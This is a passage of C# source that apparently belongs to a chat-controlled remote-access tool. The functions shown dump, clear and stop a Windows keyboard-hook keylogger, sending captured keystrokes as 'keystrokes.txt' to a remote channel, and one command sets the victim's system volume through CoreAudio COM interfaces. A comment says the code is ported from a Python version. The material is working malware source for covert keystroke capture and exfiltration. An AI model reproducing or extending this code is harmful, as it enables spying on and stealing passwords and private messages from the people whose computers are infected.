                    // the session channel can be gone; the next tick tries again
                }
            });
        }

        /// <summary>Returns and clears the buffer.</summary>
        public static async Task KeylogDump(string channelid)
        {
            string text;
            lock (keylogGate)
            {
                text = keylogBuffer.ToString();
                keylogBuffer.Clear();
            }
            if (text.Length == 0)
            {
                await Send_message(channelid, "keylog buffer empty");
                return;
            }
            await SendText(channelid, text, "keystrokes.txt");
        }

        /// <summary>Unhooks the listener, drains what is left and stops the timer.</summary>
        public static async Task KeylogStop(string channelid)
        {
            if (keylogHook == IntPtr.Zero)
            {
                await Send_message(channelid, "keylogger was not running");
                return;
            }
            UnhookWindowsHookEx(keylogHook);
            keylogHook = IntPtr.Zero;
            if (keylogThreadId != 0)
            {
                PostThreadMessage(keylogThreadId, 0x0012, IntPtr.Zero, IntPtr.Zero);
            }
            if (keylogTimer != null)
            {
                keylogTimer.Dispose();
                keylogTimer = null;
            }
            await KeylogDump(channelid);
        }

        [ComImport]
        [Guid("BCDE0395-E52F-467C-8E3D-C4579291692E")]
        private class MMDeviceEnumeratorComObject
        {
        }

        [ComImport]
        [Guid("A95664D2-9614-4F35-A746-DE8DB63617E6")]
        [InterfaceType(ComInterfaceType.InterfaceIsIUnknown)]
        private interface IMMDeviceEnumerator
        {
            int EnumAudioEndpoints(int dataFlow, int stateMask, out IntPtr devices);
            int GetDefaultAudioEndpoint(int dataFlow, int role, out IMMDevice device);
        }

        [ComImport]
        [Guid("D666063F-1587-4E43-81F1-B948E807363F")]
        [InterfaceType(ComInterfaceType.InterfaceIsIUnknown)]
        private interface IMMDevice
        {
            int Activate(ref Guid iid, int classContext, IntPtr activationParams, [MarshalAs(UnmanagedType.IUnknown)] out object instance);
        }

        [ComImport]
        [Guid("5CDF2C82-841E-4546-9722-0CF74078229A")]
        [InterfaceType(ComInterfaceType.InterfaceIsIUnknown)]
        private interface IAudioEndpointVolume
        {
            int RegisterControlChangeNotify(IntPtr notify);
            int UnregisterControlChangeNotify(IntPtr notify);
            int GetChannelCount(out uint count);
            int SetMasterVolumeLevel(float level, IntPtr eventContext);
            int SetMasterVolumeLevelScalar(float level, IntPtr eventContext);
            int GetMasterVolumeLevel(out float level);
            int GetMasterVolumeLevelScalar(out float level);
        }

        [DllImport("ole32.dll")]
        private static extern int CoInitializeEx(IntPtr reserved, int coInit);

        /// <summary>
        /// Sets the default render endpoint volume through CoreAudio. The Python source used
        /// pycaw for the same call; this declares the two interfaces directly so no package
        /// is added.
        /// </summary>
        public static async Task SetVolume(string channelid, string argument)
        {
            int requested;
            if (!int.TryParse((argument ?? string.Empty).Trim(), out requested))
            {
                await Send_message(channelid, "usage: `!volume <0-100>`");
                return;
            }
            requested = Math.Max(0, Math.Min(100, requested));
            try
            {
                CoInitializeEx(IntPtr.Zero, 0);
                IMMDeviceEnumerator enumerator = (IMMDeviceEnumerator)new MMDeviceEnumeratorComObject();
                IMMDevice device;
                if (enumerator.GetDefaultAudioEndpoint(0, 1, out device) != 0)
                {
                    await Send_message(channelid, "volume: no default playback device");
                    return;
                }
                Guid iid = typeof(IAudioEndpointVolume).GUID;
                object raw;
                if (device.Activate(ref iid, 1, IntPtr.Zero, out raw) != 0)
                {
                    await Send_message(channelid, "volume: endpoint would not activate");
                    return;
                }
                IAudioEndpointVolume endpoint = (IAudioEndpointVolume)raw;
                int result = endpoint.SetMasterVolumeLevelScalar(requested / 100f, IntPtr.Zero);
                if (result != 0)
                {
                    await Send_message(channelid, "volume: set failed with 0x" + result.ToString("X8"));
                    return;
                }
                float actual;
                endpoint.GetMasterVolumeLevelScalar(out actual);
                await Send_message(channelid, "requested `" + requested + "%` actual scalar `" + actual.ToString("0.000") + "`");
            }
            catch (Exception error)
            {
                await Send_message(channelid, "volume failed: `" + error.Message + "`");
            }
        }

        [DllImport("kernel32.dll")]
        private static extern IntPtr GetModuleHandle(string moduleName);
   }
}
